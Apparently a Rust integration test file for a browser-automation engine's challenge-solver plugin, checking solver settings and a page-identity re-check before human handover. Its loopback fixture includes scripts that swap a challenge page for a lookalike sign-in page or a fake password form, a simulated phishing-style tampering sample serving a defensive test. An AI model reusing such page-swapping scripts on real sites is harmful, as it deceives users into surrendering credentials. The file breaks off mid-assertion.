//! End-to-end integration tests for the public Challenge solver Plugin/SDK
//! handler seam (`challenge.solver`) and the engine's `needs_human`
//! page-identity re-check (`needs_human_refused`, ADRs 0033, 0104 and 0150;
//! ticket #4400).
//!
//! Contains no solving logic, scripted interactive steps, or built-in
//! third-party solver adapters (ADR 0150).
#![expect(
    clippy::disallowed_methods,
    clippy::disallowed_types,
    reason = "integration tests set up Plugin stores, read Run traces, run a local loopback HTTP fixture with std sync/net types, and drive a real Collie Daemon on test threads (ADR 0060)"
)]

use std::collections::BTreeMap;
use std::ffi::OsString;
use std::fs;
use std::io::{Read as _, Write as _};
use std::path::Path;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Condvar, Mutex};
use std::time::Duration;

use goodfetch_collie::{Collie, ConnectOptions, EngineChoice, RunOrigin};
use goodfetch_collie_client::settings::{Settings, challenge, egress, session, timeout};
use goodfetch_protocol::catalog::Product;
use goodfetch_protocol::connection::Surface;
use goodfetch_protocol::error_code::ErrorCode;
use goodfetch_protocol::home::RUN_TRACE_PLUGIN_CALLS;
use goodfetch_protocol::page::challenge::{
    ChallengeStep, ChallengeStepOutcome, ChallengeUnsolvedDetails,
};
use goodfetch_protocol::plugin::kinds::ChallengeSolveResult;
use goodfetch_protocol::settings::page_check::{PageCheck, PageMatch};
use goodfetch_test_client::{DaemonClient, Hello, HomeLayout};
use goodfetch_test_support::{
    ProvingGround, TestEnv, Tool, browser_cache, real_time_runtime, tools,
};
use serde_json::{Map, Value, json};

use super::challenge_ladder::{ladder_trace_entries, start_daemon, wait_for_human_pause_item};
use crate::page::{opened, started_with};
use crate::plugin_host::hello as plugin_hello;

const SEED: u64 = 4400;

fn env_options(env: &TestEnv) -> ConnectOptions {
    let map: BTreeMap<OsString, OsString> = env
        .env()
        .iter()
        .map(|(k, v)| (OsString::from(k), OsString::from(v)))
        .collect();
    ConnectOptions::default().environment(map)
}

/// Installs `goodfetch-scripted-plugin` in `home`'s Plugin store declaring
/// `kinds: ["challenge"]` and answering `challenge.solve` with `answer`,
/// approved in Operator policy.
fn install_challenge_plugin(home: &Path, name: &str, answer: &Value) {
    let policy = HomeLayout::of(home).operator_policy();
    fs::create_dir_all(policy.parent().unwrap()).unwrap();
    let written = fs::read_to_string(&policy).unwrap_or_else(|_| "version = \"0.1\"\n".to_owned());
    fs::write(
        &policy,
        format!("{written}\n[settings.plugins.{name}]\nallow = true\n"),
    )
    .unwrap();
    let bundle = home.join("plugins").join(name).join("1.0.0");
    fs::create_dir_all(&bundle).unwrap();
    let scripted = tools()
        .unwrap()
        .path(Tool::ScriptedPlugin)
        .unwrap()
        .to_owned();
    fs::copy(scripted, bundle.join("plugin")).unwrap();
    let script = json!({
        "hello": plugin_hello(&json!([{ "kind": "challenge", "capabilities": [] }])),
        "answers": { "challenge.solve": answer },
    });
    fs::write(bundle.join("script.json"), script.to_string()).unwrap();
    let manifest = json!({
        "manifest_version": "0.1",
        "name": name,
        "version": "1.0.0",
        "kinds": ["challenge"],
        "protocol": { "min": "0.1", "max": "0.1" },
        "entrypoint": "plugin",
        "network_level": "none",
    });
    fs::write(bundle.join("goodfetch-plugin.json"), manifest.to_string()).unwrap();
}

fn plugin_call_trace(env: &TestEnv, run_id: &str) -> Vec<Value> {
    let trace = HomeLayout::of(env.home()).run_trace(run_id, RUN_TRACE_PLUGIN_CALLS);
    let Ok(text) = fs::read_to_string(&trace) else {
        return Vec::new();
    };
    text.lines()
        .filter_map(|line| serde_json::from_str::<Value>(line).ok())
        .collect()
}

fn assert_solver_step(
    details: &ChallengeUnsolvedDetails,
    outcome: ChallengeStepOutcome,
    reason: &str,
) {
    assert!(
        details.steps.iter().any(|s| {
            s.step == ChallengeStep::ChallengeSolver && s.outcome == outcome && s.reason == reason
        }),
        "expected challenge_solver ({outcome:?}, {reason}) in {details:?}"
    );
}

fn trigger_and_wait(
    trigger: &Arc<Gate>,
    ready: &Arc<Gate>,
) -> impl std::future::Future<Output = bool> {
    let trigger = Arc::clone(trigger);
    let ready = Arc::clone(ready);
    async move {
        tokio::task::spawn_blocking(move || {
            trigger.open();
            ready.wait(Duration::from_secs(15))
        })
        .await
        .unwrap()
    }
}

/// Settings cases for `challenge.solver` (ADRs 0033, 0104 and 0150):
/// - unset skips Step 4 cleanly with no solver invocation;
/// - a list (`["a", "b"]`) or blank string is refused with `setting_invalid`;
/// - an unknown solver name is refused at `run.start` and `run.new_session`;
/// - two registered SDK handlers without explicit `challenge.solver` fail
///   `connect()`, while naming one succeeds;
/// - one registered SDK handler sets `challenge.solver` with origin
///   `registered`, and Session-level `challenge.solver: null` clears it so
///   Step 4 skips cleanly with zero solver calls.
///
/// Covers: `setting:challenge.solver`, `error:setting_invalid`, `error:challenge_unsolved`
#[test]
fn challenge_solver_settings_cover_one_solver_unset_session_clear_and_refusals() {
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();

    // 1. Unset `challenge.solver` skips Step 4 cleanly and refuses invalid values.
    let settings = Map::from_iter([
        ("egress".to_owned(), json!({ "offline": true })),
        (
            "timeout".to_owned(),
            json!({ "challenge_wait": 120, "challenge": 5_000 }),
        ),
        (
            "session".to_owned(),
            json!({ "recovery": { "human_pause": false } }),
        ),
    ]);
    let mut engine = started_with(
        &env,
        &cache,
        &proving_ground,
        "unset-solver",
        &settings,
        |_| {},
    );

    // List, blank string, and unknown solver names are refused with `setting_invalid`.
    let mut assert_session_solver_refused = |id: i64, value: Value| {
        let refused = engine.ask(
            id,
            "run.new_session",
            &json!({
                "run_id": "unset-solver",
                "settings": { "challenge": { "solver": value } },
            }),
        );
        assert_eq!(
            refused["error"]["data"]["code"],
            json!("setting_invalid"),
            "expected setting_invalid for {value}: {refused}"
        );
        assert_eq!(
            refused["error"]["data"]["key"],
            json!("challenge.solver"),
            "{refused}"
        );
    };
    assert_session_solver_refused(2, json!(["solver_a", "solver_b"]));
    assert_session_solver_refused(3, json!(""));
    assert_session_solver_refused(4, json!("no_such_solver"));

    // Unset: Challenge hits Step 2 (`timed_wait`), skips Step 4 cleanly.
    let page = opened(&engine.ask(5, "run.new_page", &json!({ "run_id": "unset-solver" }))).page_id;
    let url = proving_ground.url("5.access.test", "/corpus/interstitial");
    let reply = engine.ask(6, "page.goto", &json!({ "page_id": page, "url": url }));
    assert_eq!(
        reply["error"]["data"]["code"],
        json!("challenge_unsolved"),
        "{reply}"
    );
    let steps = reply["error"]["data"]["steps"]
        .as_array()
        .expect("steps present");
    assert!(
        steps.iter().all(|s| s["step"] != json!("challenge_solver")),
        "unset challenge.solver must skip Step 4 cleanly: {steps:?}"
    );
    let usage = engine.ask(7, "run.usage", &json!({ "run_id": "unset-solver" }));
    assert!(
        usage["result"].get("plugins").is_none(),
        "unset challenge.solver must record zero plugin calls: {usage}"
    );
    let _ = engine.ask(8, "run.finish", &json!({ "run_id": "unset-solver" }));
    let _ = engine.finish();

    // 2. SDK registration cases + Session-level `challenge.solver: null` clear.
    let env2 = TestEnv::new();
    let (_stops, _endpoint, _token) = start_daemon(&env2, &cache, &proving_ground);
    real_time_runtime().block_on(async {
        // Two registered handlers without `challenge.solver` fail `connect()`.
        let ambig = Collie::connect(
            env_options(&env2)
                .engine(EngineChoice::Daemon)
                .challenge_solver("alpha")
                .challenge_solver("beta"),
        )
        .await
        .unwrap_err();
        assert_eq!(ambig.code(), ErrorCode::SETTING_INVALID, "{ambig}");
        assert!(
            ambig.fix().is_some_and(|f| f.contains("challenge.solver")),
            "{ambig:?}"
        );

        // Two registered handlers WITH explicit `challenge.solver` naming one succeed.
        let picked = Collie::connect(
            env_options(&env2)
                .engine(EngineChoice::Daemon)
                .challenge_solver("alpha")
                .challenge_solver("beta")
                .settings(Settings::new().set(challenge::SOLVER, Some("alpha".to_owned()))),
        )
        .await
        .unwrap();
        picked.close().await.unwrap();

        // Unknown solver on `run.start` fails with `setting_invalid`.
        let plain = Collie::connect(env_options(&env2).engine(EngineChoice::Daemon))
            .await
            .unwrap();
        let unknown_run = plain
            .start()
            .settings(Settings::new().set(challenge::SOLVER, Some("missing_solver".to_owned())))
            .await
            .unwrap_err();
        assert_eq!(
            unknown_run.code(),
            ErrorCode::SETTING_INVALID,
            "{unknown_run}"
        );
        plain.close().await.unwrap();

        // One registered handler sets `challenge.solver` with origin `registered`,
        // and clearing `challenge.solver: None` on a Session skips Step 4 with zero calls.
        let one = Collie::connect(
            env_options(&env2)
                .engine(EngineChoice::Daemon)
                .challenge_solver("solo_solver"),
        )
        .await
        .unwrap();
        let explained = one
            .explain_settings()
            .keys(["challenge.solver"])
            .await
            .unwrap();
        let row = explained
            .settings
            .iter()
            .find(|r| r.key == "challenge.solver")
            .expect("explain row for challenge.solver");
        assert_eq!(row.value, json!("solo_solver"));
        assert_eq!(row.origin, Some(RunOrigin::Registered));

        let mut stream = one.challenge_requests("solo_solver").unwrap();
        let solver_called = Arc::new(AtomicBool::new(false));
        let solver_called_bg = Arc::clone(&solver_called);
        let handler_task = tokio::spawn(async move {
            if let Some(call) = stream.next().await {
                solver_called_bg.store(true, Ordering::SeqCst);
                let _ = call.unwrap().answer(ChallengeSolveResult::default());
            }
        });

        let run = one
            .start()
            .settings(
                Settings::new()
                    .set(egress::OFFLINE, true)
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(session::recovery::HUMAN_PAUSE, false),
            )
            .await
            .unwrap();
        let cleared_session = run
            .new_session()
            .settings(Settings::new().set(challenge::SOLVER, None))
            .await
            .unwrap();
        let cleared_page = cleared_session.new_page().await.unwrap();
        let err = cleared_page.goto(&url).await.unwrap_err();
        assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
        let details: ChallengeUnsolvedDetails = err.details().expect("challenge_unsolved details");
        assert!(
            details
                .steps
                .iter()
                .all(|s| s.step != ChallengeStep::ChallengeSolver),
            "Session-cleared challenge.solver must skip Step 4: {details:?}"
        );
        assert!(
            !solver_called.load(Ordering::SeqCst),
            "Session-cleared challenge.solver must not invoke the registered SDK handler"
        );

        run.finish().await.unwrap();
        one.close().await.unwrap();
        handler_task.await.unwrap();
    });
}

/// An installed confined Challenge solver Plugin named by `challenge.solver`
/// receives `challenge.solve` in Step 4, is accounted in Usage and the Plugin
/// call trace, and when it answers `needs_human: true` while the page is still
/// the challenged one, the engine's re-check confirms the handover and opens a
/// Human pause shown in "Needs you" with `step: "challenge"` (ADRs 0033, 0150;
/// story:8-86).
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `plugin-kind:challenge`, `error:challenge_unsolved`
#[test]
fn challenge_solver_plugin_needs_human_opens_human_pause_on_unchanged_page() {
    let env = TestEnv::new();
    install_challenge_plugin(
        env.home(),
        "scripted-solver",
        &json!({ "result": { "needs_human": true, "reason": "interactive_verification" } }),
    );
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let mut setup = DaemonClient::opened(
        &endpoint,
        &Hello::needing(Product::Collie)
            .surface(Surface::Rust)
            .token(&token),
    );
    let started = setup.call(
        1,
        "run.start",
        &json!({
            "run_id": "plugin-needs-human",
            "settings": {
                "egress": { "offline": true },
                "timeout": { "challenge_wait": 120, "challenge": 10_000, "human_pause": 60_000 },
                "challenge": { "solver": "scripted-solver" },
                "session": { "recovery": { "human_pause": true } },
            }
        }),
    );
    assert!(started["error"].is_null(), "run.start failed: {started}");
    let page = opened(&setup.call(
        2,
        "run.new_page",
        &json!({ "run_id": "plugin-needs-human" }),
    ));
    let url = proving_ground.url("5.access.test", "/corpus/interstitial");

    let endpoint_nav = endpoint.clone();
    let token_nav = token.clone();
    let page_id_nav = page.page_id.clone();
    let url_nav = url.clone();
    let nav = std::thread::spawn(move || {
        let mut caller = DaemonClient::opened(
            &endpoint_nav,
            &Hello::needing(Product::Collie)
                .surface(Surface::Rust)
                .token(&token_nav),
        );
        caller.call(
            1,
            "page.goto",
            &json!({ "page_id": page_id_nav, "url": url_nav }),
        )
    });

    let mut person = DaemonClient::opened(
        &endpoint,
        &Hello::needing(Product::Collie)
            .surface(Surface::Cli)
            .token(&token),
    );
    let mut person_id = 0_i64;
    let item =
        wait_for_human_pause_item(&mut person, &mut person_id, "plugin-needs-human", |item| {
            item["details"]["page"] == json!(page.page_id)
                && item["details"]["step"] == json!("challenge")
        });
    assert_eq!(item["kind"], json!("human_pause"), "{item}");

    person_id += 1;
    let declined = person.call(
        person_id,
        "page.pause_answer",
        &json!({ "page_id": page.page_id, "answer": "decline", "note": "verified handover" }),
    );
    assert_eq!(declined["result"]["accepted"], json!(true), "{declined}");

    let reply = nav.join().expect("nav thread joins");
    assert_eq!(
        reply["error"]["data"]["code"],
        json!("challenge_unsolved"),
        "{reply}"
    );
    let steps = reply["error"]["data"]["steps"]
        .as_array()
        .expect("steps present");
    assert!(
        steps.iter().any(|s| {
            s["step"] == json!("challenge_solver")
                && s["outcome"] == json!("not_cleared")
                && s["reason"] == json!("needs_human")
        }),
        "expected challenge_solver=not_cleared (needs_human) in {steps:?}"
    );
    assert!(
        steps.iter().any(|s| {
            s["step"] == json!("human_pause")
                && s["outcome"] == json!("not_cleared")
                && s["reason"] == json!("human_pause_declined")
        }),
        "expected human_pause step after confirmed needs_human in {steps:?}"
    );

    let usage = setup.call(3, "run.usage", &json!({ "run_id": "plugin-needs-human" }));
    assert!(
        usage["result"]["plugins"]
            .as_array()
            .is_some_and(|list| list
                .iter()
                .any(|p| p["plugin"] == json!("scripted-solver") && p["calls"] == json!(1))),
        "expected 1 accounted call for scripted-solver in {usage}"
    );
    let _ = setup.call(4, "run.finish", &json!({ "run_id": "plugin-needs-human" }));

    let calls = plugin_call_trace(&env, "plugin-needs-human");
    assert!(
        calls.iter().any(|c| {
            c["plugin"] == json!("scripted-solver")
                && c["kind"] == json!("challenge")
                && c["method"] == json!("challenge.solve")
        }),
        "expected challenge.solve call in plugin-calls trace: {calls:?}"
    );
    let trace = ladder_trace_entries(&env, "plugin-needs-human");
    assert!(
        trace.iter().any(|entry| {
            entry["step"] == json!("challenge_solver")
                && entry["state"] == json!("human_paused")
                && entry["reason"] == json!("needs_human")
        }),
        "expected challenge_solver -> human_paused Provenance entry: {trace:?}"
    );
}

/// Synchronized one-shot gate used by the local HTTP test fixture so the
/// browser deterministically navigates to `/lookalike` or mutates its DOM
/// while `challenge.solve` is in flight, with zero blind sleeps (ADR 0064).
#[derive(Default)]
struct Gate {
    open: Mutex<bool>,
    notify: Condvar,
}

impl Gate {
    fn open(&self) {
        let mut guard = self.open.lock().unwrap();
        *guard = true;
        self.notify.notify_all();
    }

    fn wait(&self, timeout: Duration) -> bool {
        let guard = self.open.lock().unwrap();
        let (guard, _) = self
            .notify
            .wait_timeout_while(guard, timeout, |ready| !*ready)
            .unwrap();
        *guard
    }
}

struct IdentityFixture {
    move_trigger: Arc<Gate>,
    lookalike_ready: Arc<Gate>,
    tamper_trigger: Arc<Gate>,
    tamper_ready: Arc<Gate>,
    clear_trigger: Arc<Gate>,
    cleared_ready: Arc<Gate>,
    stop: Arc<AtomicBool>,
    port: u16,
    thread: Option<std::thread::JoinHandle<()>>,
}

impl IdentityFixture {
    fn start() -> Self {
        use std::net::TcpListener;

        let listener = TcpListener::bind("127.0.0.1:0").expect("bind loopback fixture");
        let port = listener.local_addr().expect("local addr").port();

        let move_trigger = Arc::new(Gate::default());
        let lookalike_ready = Arc::new(Gate::default());
        let tamper_trigger = Arc::new(Gate::default());
        let tamper_ready = Arc::new(Gate::default());
        let clear_trigger = Arc::new(Gate::default());
        let cleared_ready = Arc::new(Gate::default());
        let stop = Arc::new(AtomicBool::new(false));

        let move_t = Arc::clone(&move_trigger);
        let lookalike_r = Arc::clone(&lookalike_ready);
        let tamper_t = Arc::clone(&tamper_trigger);
        let tamper_r = Arc::clone(&tamper_ready);
        let clear_t = Arc::clone(&clear_trigger);
        let cleared_r = Arc::clone(&cleared_ready);
        let stop_bg = Arc::clone(&stop);

        let thread = std::thread::spawn(move || {
            for incoming in listener.incoming() {
                if stop_bg.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = incoming else {
                    break;
                };
                let move_t = Arc::clone(&move_t);
                let lookalike_r = Arc::clone(&lookalike_r);
                let tamper_t = Arc::clone(&tamper_t);
                let tamper_r = Arc::clone(&tamper_r);
                let clear_t = Arc::clone(&clear_t);
                let cleared_r = Arc::clone(&cleared_r);
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0_u8; 2048];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let target = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let (status, extra_headers, body) = match target {
                        "/challenge/stay" | "/challenge/false-solved" | "/challenge/fail" => (
                            "428 Precondition Required",
                            "",
                            "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div></body></html>",
                        ),
                        "/challenge/move" => (
                            "428 Precondition Required",
                            "",
                            "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div><script>fetch('/wait-move').then(r => r.text()).then(t => { if (t === 'move') window.location.replace('/lookalike'); });</script></body></html>",
                        ),
                        "/wait-move" => {
                            let _ = move_t.wait(Duration::from_secs(20));
                            ("200 OK", "Cache-Control: no-store\r\n", "move")
                        }
                        "/lookalike" => (
                            "200 OK",
                            "",
                            "<!doctype html><html><head><title>Sign in</title></head><body><h1>Sign in</h1><script>fetch('/lookalike-ready');</script></body></html>",
                        ),
                        "/lookalike-ready" => {
                            lookalike_r.open();
                            ("200 OK", "Cache-Control: no-store\r\n", "ok")
                        }
                        "/challenge/tamper" => (
                            "428 Precondition Required",
                            "",
                            "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div><script>fetch('/wait-tamper').then(r => r.text()).then(t => { if (t === 'tamper') { document.body.innerHTML = '<h1>Sign in</h1><form><input name=\"password\" type=\"password\"></form>'; fetch('/tamper-ready'); } });</script></body></html>",
                        ),
                        "/wait-tamper" => {
                            let _ = tamper_t.wait(Duration::from_secs(20));
                            ("200 OK", "Cache-Control: no-store\r\n", "tamper")
                        }
                        "/tamper-ready" => {
                            tamper_r.open();
                            ("200 OK", "Cache-Control: no-store\r\n", "ok")
                        }
                        "/challenge/clear" => (
                            "428 Precondition Required",
                            "",
                            "<!doctype html><html><head><title>Verify</title></head><body><div id=\"sec-if-cpt-container\">sec_cpt challenge</div><script>fetch('/wait-clear').then(r => r.text()).then(t => { if (t === 'clear') window.location.replace('/cleared'); });</script></body></html>",
                        ),
                        "/wait-clear" => {
                            let _ = clear_t.wait(Duration::from_secs(20));
                            ("200 OK", "Cache-Control: no-store\r\n", "clear")
                        }
                        "/cleared" => (
                            "200 OK",
                            "",
                            "<!doctype html><html><head><title>Cleared</title></head><body><h1>Cleared</h1><script>fetch('/cleared-ready');</script></body></html>",
                        ),
                        "/cleared-ready" => {
                            cleared_r.open();
                            ("200 OK", "Cache-Control: no-store\r\n", "ok")
                        }
                        _ => ("404 Not Found", "", "not found"),
                    };
                    let content_type = if target.starts_with("/wait-") || target.ends_with("-ready")
                    {
                        "text/plain; charset=utf-8"
                    } else {
                        "text/html; charset=utf-8"
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\n{extra_headers}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        Self {
            move_trigger,
            lookalike_ready,
            tamper_trigger,
            tamper_ready,
            clear_trigger,
            cleared_ready,
            stop,
            port,
            thread: Some(thread),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.port)
    }
}

impl Drop for IdentityFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        self.move_trigger.open();
        self.tamper_trigger.open();
        self.clear_trigger.open();
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.port));
        if let Some(handle) = self.thread.take() {
            let _ = handle.join();
        }
    }
}

/// End-to-end verification of a registered Challenge solver SDK handler and
/// the engine's `needs_human` page-identity re-check (ADRs 0033, 0104, 0150;
/// story:8-86):
/// 1. `needs_human` on an unchanged challenged page opens a Human pause;
/// 2. `needs_human` after the page navigated to `/lookalike` is refused with
///    `needs_human_refused` (`page_url_changed`) WITHOUT opening a Human pause;
/// 3. `needs_human` after in-place DOM tampering removes the challenge markers
///    is refused with `needs_human_refused` (`page_no_longer_challenged`)
///    WITHOUT opening a Human pause;
/// 4. `solved: true` on a still-challenged page is still re-checked by the
///    Page check and ends `not_cleared`;
/// 5. an SDK handler exception (`challenge_handler_failed`) records
///    `service_failed` and lets the ladder continue.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `plugin-kind:challenge`, `error:challenge_unsolved`
#[test]
fn challenge_solver_sdk_handler_rechecks_page_identity_and_refuses_moved_page_without_human_pause()
{
    let fixture = IdentityFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let move_trigger = Arc::clone(&fixture.move_trigger);
    let lookalike_ready = Arc::clone(&fixture.lookalike_ready);
    let tamper_trigger = Arc::clone(&fixture.tamper_trigger);
    let tamper_ready = Arc::clone(&fixture.tamper_ready);
    let clear_trigger = Arc::clone(&fixture.clear_trigger);
    let cleared_ready = Arc::clone(&fixture.cleared_ready);

    let stay_url = fixture.url("/challenge/stay");
    let move_url = fixture.url("/challenge/move");
    let tamper_url = fixture.url("/challenge/tamper");
    let false_solved_url = fixture.url("/challenge/false-solved");
    let clear_url = fixture.url("/challenge/clear");
    let fail_url = fixture.url("/challenge/fail");

    let run_id = real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let mut requests = collie.challenge_requests("sdk_solver").unwrap();

        let handler_task = tokio::spawn(async move {
            let mut seen_urls = Vec::new();
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                assert!(
                    req.page_id.is_some() && req.session_id.is_some(),
                    "challenge.solve must carry page_id and session_id: {req:?}"
                );
                assert_eq!(req.kind, "akamai_checkpoint", "{req:?}");
                seen_urls.push(req.url.clone());

                if req.url.ends_with("/challenge/stay") {
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/challenge/move") {
                    assert!(
                        trigger_and_wait(&move_trigger, &lookalike_ready).await,
                        "page must commit /lookalike before returning needs_human"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/challenge/tamper") {
                    assert!(
                        trigger_and_wait(&tamper_trigger, &tamper_ready).await,
                        "DOM tampering must complete before returning needs_human"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/challenge/false-solved") {
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/challenge/clear") {
                    assert!(
                        trigger_and_wait(&clear_trigger, &cleared_ready).await,
                        "page must commit /cleared before returning solved"
                    );
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/challenge/fail") {
                    call.fail("sdk solver error".into()).unwrap();
                } else {
                    panic!("unexpected challenge.solve URL: {}", req.url);
                }
            }
            seen_urls
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();
        let run_id = run.id().to_string();

        // 1. Unchanged page + `needs_human: true` -> opens Human pause in "Needs you".
        let page_stay = run.new_page().await.unwrap();
        let page_stay_id = page_stay.id().0.clone();
        let endpoint_p = endpoint.clone();
        let token_p = token.clone();
        let person_task = tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &endpoint_p,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&token_p),
            );
            let mut id = 0_i64;
            let item = wait_for_human_pause_item(&mut person, &mut id, "sdk-stay", |item| {
                item["details"]["page"] == json!(page_stay_id)
                    && item["details"]["step"] == json!("challenge")
            });
            assert_eq!(item["kind"], json!("human_pause"), "{item}");
            id += 1;
            let ans = person.call(
                id,
                "page.pause_answer",
                &json!({ "page_id": page_stay_id, "answer": "decline" }),
            );
            assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
        });
        let err_stay = page_stay.goto(&stay_url).await.unwrap_err();
        person_task.await.unwrap();
        assert_eq!(err_stay.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_stay}");
        let stay_details: ChallengeUnsolvedDetails = err_stay.details().unwrap();
        assert_solver_step(
            &stay_details,
            ChallengeStepOutcome::NotCleared,
            "needs_human",
        );
        assert!(
            stay_details
                .steps
                .iter()
                .any(|s| s.step == ChallengeStep::HumanPause),
            "unchanged page must enter HumanPause: {stay_details:?}"
        );

        // 2. Page moved to `/lookalike` before `needs_human: true` -> refused
        //    with `needs_human_refused` (`page_url_changed`) WITHOUT opening Human pause.
        let page_move = run.new_page().await.unwrap();
        let err_move = page_move.goto(&move_url).await.unwrap_err();
        assert_eq!(err_move.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_move}");
        let move_details: ChallengeUnsolvedDetails = err_move.details().unwrap();
        assert_solver_step(
            &move_details,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_url_changed",
        );
        assert!(
            move_details
                .steps
                .iter()
                .all(|s| s.step != ChallengeStep::HumanPause),
            "refused needs_human must NOT open a Human pause: {move_details:?}"
        );

        // 3. In-place DOM tampering removes challenge markers without navigating ->
        //    refused with `needs_human_refused` (`page_no_longer_challenged`), NO Human pause.
        let page_tamper = run.new_page().await.unwrap();
        let err_tamper = page_tamper.goto(&tamper_url).await.unwrap_err();
        assert_eq!(
            err_tamper.code(),
            ErrorCode::CHALLENGE_UNSOLVED,
            "{err_tamper}"
        );
        let tamper_details: ChallengeUnsolvedDetails = err_tamper.details().unwrap();
        assert_solver_step(
            &tamper_details,
            ChallengeStepOutcome::NeedsHumanRefused,
            "page_no_longer_challenged",
        );
        assert!(
            tamper_details
                .steps
                .iter()
                .all(|s| s.step != ChallengeStep::HumanPause),
            "tampered DOM must NOT open a Human pause: {tamper_details:?}"
        );

        // Confirm zero Human pauses are left open in "Needs you".
        let endpoint_chk = endpoint.clone();
        let token_chk = token.clone();
        tokio::task::spawn_blocking(move || {
            let mut person = DaemonClient::opened(
                &endpoint_chk,
                &Hello::needing(Product::Collie)
                    .surface(Surface::Cli)
                    .token(&token_chk),
            );
            let listed = person.call(1, "needs_you.list", &json!({ "kinds": ["human_pause"] }));
            assert_eq!(listed["result"]["items"], json!([]), "{listed}");
        })
        .await
        .unwrap();

        // 4. False `solved: true` on still-challenged page fails Page check -> `not_cleared`.
        let unattended_session = run
            .new_session()
            .settings(Settings::new().set(session::recovery::HUMAN_PAUSE, false))
            .await
            .unwrap();
        let page_false = unattended_session.new_page().await.unwrap();
        let err_false = page_false.goto(&false_solved_url).await.unwrap_err();
        assert_eq!(
            err_false.code(),
            ErrorCode::CHALLENGE_UNSOLVED,
            "{err_false}"
        );
        let false_details: ChallengeUnsolvedDetails = err_false.details().unwrap();
        assert_solver_step(
            &false_details,
            ChallengeStepOutcome::NotCleared,
            "still_challenge",
        );

        // 5. `solved: true` after the page clears to a 200 OK destination passes
        //    the Page check and returns `Ok(Some(Response))` cleanly.
        let page_clear = unattended_session.new_page().await.unwrap();
        let cleared_resp = page_clear
            .goto(&clear_url)
            .await
            .unwrap()
            .expect("cleared document response");
        assert_eq!(cleared_resp.status(), 200);
        assert!(
            cleared_resp.url().ends_with("/cleared"),
            "expected cleared URL: {}",
            cleared_resp.url()
        );

        // 6. SDK handler failure records `service_failed` (`challenge_handler_failed`).
        let page_fail = unattended_session.new_page().await.unwrap();
        let err_fail = page_fail.goto(&fail_url).await.unwrap_err();
        assert_eq!(err_fail.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_fail}");
        let fail_details: ChallengeUnsolvedDetails = err_fail.details().unwrap();
        assert_solver_step(
            &fail_details,
            ChallengeStepOutcome::ServiceFailed,
            "challenge_handler_failed",
        );

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        let seen = handler_task.await.unwrap();
        assert_eq!(
            seen.len(),
            6,
            "all 6 subcases must have called sdk_solver: {seen:?}"
        );
        run_id
    });

    let trace = ladder_trace_entries(&env, &run_id);
    assert!(
        trace.iter().any(|entry| {
            entry["step"] == json!("challenge_solver")
                && entry["outcome"] == json!("passed")
                && entry["reason"] == json!("page_check_passed")
                && entry["state"] == json!("passed")
        }),
        "expected challenge_solver passed entry in Run trace: {trace:?}"
    );
    assert!(
        trace.iter().any(|entry| {
            entry["step"] == json!("challenge_solver")
                && entry["outcome"] == json!("needs_human_refused")
                && entry["reason"] == json!("page_url_changed")
